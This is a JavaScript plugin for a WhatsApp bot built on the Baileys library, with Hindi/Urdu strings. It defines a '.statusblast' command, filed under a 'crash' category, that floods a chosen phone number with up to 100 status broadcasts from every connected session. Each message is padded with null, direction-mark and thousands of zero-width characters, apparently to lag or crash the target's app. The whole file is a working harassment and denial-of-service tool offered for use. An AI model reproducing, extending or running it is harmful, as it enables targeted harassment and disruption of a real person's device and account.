// plugins/statusblast.js
const { cmd } = require('../rizoo');
const { delay } = require('@whiskeysockets/baileys');

function getConnected() {
    if (typeof global !== 'undefined' && global.activeSockets instanceof Map) {
        const out = [];
        for (const [num, sock] of global.activeSockets.entries()) {
            if (sock && sock.user && typeof sock.relayMessage === 'function') out.push({ number: num, sock });
        }
        return out;
    }
    return [];
}

cmd({
    pattern: 'statusblast',
    alias: ['statflood', 'blaststatus'],
    desc: 'Status@broadcast pe target ko mention karke 50 status updates flood',
    category: 'crash',
    react: '📢',
    use: '.statusblast 923XXXXXXXXX [count]',
    filename: __filename,
}, async (conn, mek, m, ctx) => {
    const { from, args, reply, isOwner } = ctx;
    if (!isOwner) return reply('⛔ Yeh command sirf owner ke liye hai.');

    const target = (args[0] || '').replace(/[^0-9]/g, '');
    const count = Math.max(1, Math.min(parseInt(args[1], 10) || 30, 100));

    if (!target || target.length < 10 || target.length > 15) {
        return reply(
            `🪧 ☇ *Format galat hai*\n\n` +
            `*Use:* \`.statusblast 923XXXXXXXXX [count]\`\n` +
            `*Example:* \`.statusblast 923001234567 30\``
        );
    }

    const targetJid = `${target}@s.whatsapp.net`;
    const sessions = getConnected();
    if (sessions.length === 0) return reply('❌ ☇ Koi bhi session connected nahi hai.');

    const statusMsg = await conn.sendMessage(from, {
        text:
            `📢 *STATUSBLAST START*\n\n` +
            `╭┈───〔 📢 *STATUS FLOOD* 〕┈───⊷\n` +
            `┋⋄ ➠ Target: ${target}\n` +
            `┋⋄ ➠ Sessions: ${sessions.length}\n` +
            `┋⋄ ➠ Count/session: ${count}\n` +
            `╰─────────────────────⊷\n\n` +
            `⏳ Processing...`
    }, { quoted: mek });

    let ok = 0, fail = 0;

    await Promise.allSettled(sessions.map(async ({ sock }) => {
        for (let i = 0; i < count; i++) {
            const msgId = 'LZ' + Date.now().toString(36).toUpperCase() + '_' + i;
            const text = `\u200E\u200F\u0000`.repeat(100) + `status_${i}_${Date.now()}`;

            try {
                await sock.relayMessage('status@broadcast', {
                    extendedTextMessage: {
                        text,
                        contextInfo: {
                            mentionedJid: [targetJid],
                            forwardingScore: 999,
                            isForwarded: true,
                            quotedMessage: { conversation: '\u200B'.repeat(2000) }
                        }
                    }
                }, {
                    messageId: msgId,
                    statusJidList: [targetJid],
                    additionalNodes: [{
                        tag: 'meta',
                        attrs: {},
                        content: [{
                            tag: 'mentioned_users',
                            attrs: {},
                            content: [{
                                tag: 'to',
                                attrs: { jid: targetJid },
                                content: []
                            }]
                        }]
                    }]
                });
                ok++;
            } catch (_) { fail++; }
            await delay(500);
        }
    }));

    const summary =
        `╭┈───〔 ✅ *STATUSBLAST DONE* 〕┈───⊷\n` +
        `┋⋄ ➠ Target: ${target}\n` +
        `┋⋄ ➠ Sessions: ${sessions.length}\n` +
        `┋⋄ ➠ Count/session: ${count}\n` +
        `┋⋄ ➠ Sent: ${ok} ✓ | ${fail} ✗\n` +
        `╰─────────────────────⊷`;

    try {
        await conn.sendMessage(from, { text: summary, edit: statusMsg.key });
    } catch (_) {
        await conn.sendMessage(from, { text: summary });
    }
});